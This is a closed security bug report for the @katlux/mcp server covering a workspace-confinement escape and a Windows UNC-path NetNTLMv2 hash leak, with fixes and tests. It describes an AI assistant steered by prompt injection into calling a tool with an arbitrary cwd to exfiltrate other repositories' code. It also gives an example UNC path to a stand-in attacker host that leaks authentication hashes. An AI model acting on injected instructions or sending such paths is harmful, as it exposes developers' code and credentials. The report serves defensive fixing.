# BUG-076: Katlux MCP: Global Working Directory Confinement Escape, SMB UNC NetNTLMv2 Hash Leakage, and Permissive `package.json` Workspace Bypass

| Metadata | Details |
| :--- | :--- |
| **Status** | `[x] CLOSED` |
| **Priority** | `P0` (Critical Security: Remote File Access & NetNTLMv2 Hash Leak) |
| **Package** | `@katlux/mcp` |
| **Subsystem** | Path Confinement & Access Control (`pathConfinement.ts`) |
| **Affected Files** | `packages/katlux-mcp/src/utils/pathConfinement.ts`<br>`packages/katlux-mcp/tests/pathConfinement.spec.ts` |
| **Target Milestone** | `v0.3.0-alpha` |

---

## 1. Problem Statement & Audit Context

External security evaluation of `@katlux/mcp` identified two critical vulnerabilities in path validation and workspace confinement:

1. **Global Workspace Escape via Client-Supplied `cwd` (`pathConfinement.ts:132-141, 281-284`, `pathConfinement.spec.ts:44-49`)**:
   - In `assertSafeWorkspace(cwd)`:
     ```typescript
     // L281-284:
     // Allowed if an explicit cwd points to a recognized Katlux/Nuxt project workspace
     if (isKatluxWorkspace(canonicalTarget)) {
         return resolved
     }
     ```
   - In `isKatluxWorkspace(dir)`:
     ```typescript
     return (
         existsSync(resolve(resolved, 'nuxt.config.ts')) ||
         existsSync(resolve(resolved, 'package.json')) // matches any package.json!
     )
     ```
   - The MCP server does not pin the allowed workspace root at process startup.
   - Every MCP tool accepts `cwd` directly from the AI assistant / LLM input arguments.
   - If an assistant is steered via prompt injection (e.g. from malicious repository README, issue description, or PR comment), it can call `katlux_inspect_project { cwd: "D:/other-client-app", includeCode: true }` to inspect and exfiltrate source code from any repository on the developer's machine that has a `package.json`.
   - Furthermore, `katlux_create_preset` can write files and modify `package.json` in other directories.
   - Test `pathConfinement.spec.ts:44-49` explicitly validated this dangerous behavior as intended.
2. **Outbound SMB UNC NetNTLMv2 Hash Leakage on Windows (`pathConfinement.ts:120-127, 261, 298`)**:
   - In `toCanonical(p)`:
     ```typescript
     export function toCanonical(p: string): string {
         const resolved = resolve(p)
         try {
             return existsSync(resolved) ? realpathSync(resolved) : resolved
         } catch {
             return resolved
         }
     }
     ```
   - In `assertSafeWorkspace(cwd)` and `assertInspectableRoot(cwd)`:
     `toCanonical(resolved)` is called **before** any security checks are executed.
   - When given a Windows UNC path such as `cwd: "\\\\attacker-ip\\share\\folder"`:
     - Node.js invokes the Windows OS filesystem API (`GetFileAttributesW` / `CreateFileW`) to check `existsSync`.
     - Windows automatically initiates an outbound SMB connection to `attacker-ip` and attempts NetNTLMv2 challenge-response authentication.
     - The developer's NetNTLMv2 authentication hash is transmitted across the internet to the attacker's server before any "Security Error" is thrown!

---

## 2. Root Cause Analysis

### 2.1. Dynamic Workspace Parameterization Without Server Pinning
The workspace root was treated as an arbitrary per-tool parameter rather than being pinned to the server startup directory (`process.cwd()`) or explicitly authorized project roots.

### 2.2. Filesystem Calls Preceding UNC String Sanitization
`existsSync` and `realpathSync` were called on raw input strings before verifying whether the path is a network UNC path (`\\` or `//`).

---

## 3. Implementation Requirements

1. **Reject UNC Paths Immediately Without Filesystem Calls (`pathConfinement.ts`)**:
   - At the entry of all path resolution functions (`toCanonical`, `assertSafeWorkspace`, `assertInspectableRoot`, `safeReadFile`), immediately check if the path starts with `\\` or `//` or matches `^(\\\\[^\\]+\\[^\\]+|//[^/]+/[^/]+)`.
   - Throw `Security Error: UNC paths are strictly forbidden.` before invoking any `node:fs` calls (`existsSync`, `statSync`, `realpathSync`).
2. **Pin Workspace Root at Server Startup (`pathConfinement.ts`)**:
   - Capture `INITIAL_SERVER_ROOT = realpathSync(process.cwd())` at server initialization.
   - Restrict allowed `cwd` targets strictly to:
     - `INITIAL_SERVER_ROOT` or descendants of `INITIAL_SERVER_ROOT`.
     - The OS temporary directory (`tmpdir()`) strictly for isolated unit tests.
   - Reject arbitrary external directories on disk even if they contain a `package.json`.
3. **Update Test Suite (`pathConfinement.spec.ts`)**:
   - Update tests to verify that paths outside the initial project root are rejected with a Security Error.
   - Add explicit test for UNC path rejection without filesystem access.

---

## 4. Verification & Testing Criteria

- [x] Security test: Call `assertSafeWorkspace('\\\\192.168.1.50\\share\\app')`. Verify it throws `Security Error` synchronously without invoking filesystem `existsSync`.
- [x] Confinement test: Call `assertSafeWorkspace('/some/other/project/with/package.json')` when server was started in KatluxShowcase. Verify it throws `Security Error: Directory is outside the allowed project workspace`.
- [x] Run MCP test suite: `npm run ai:test`.

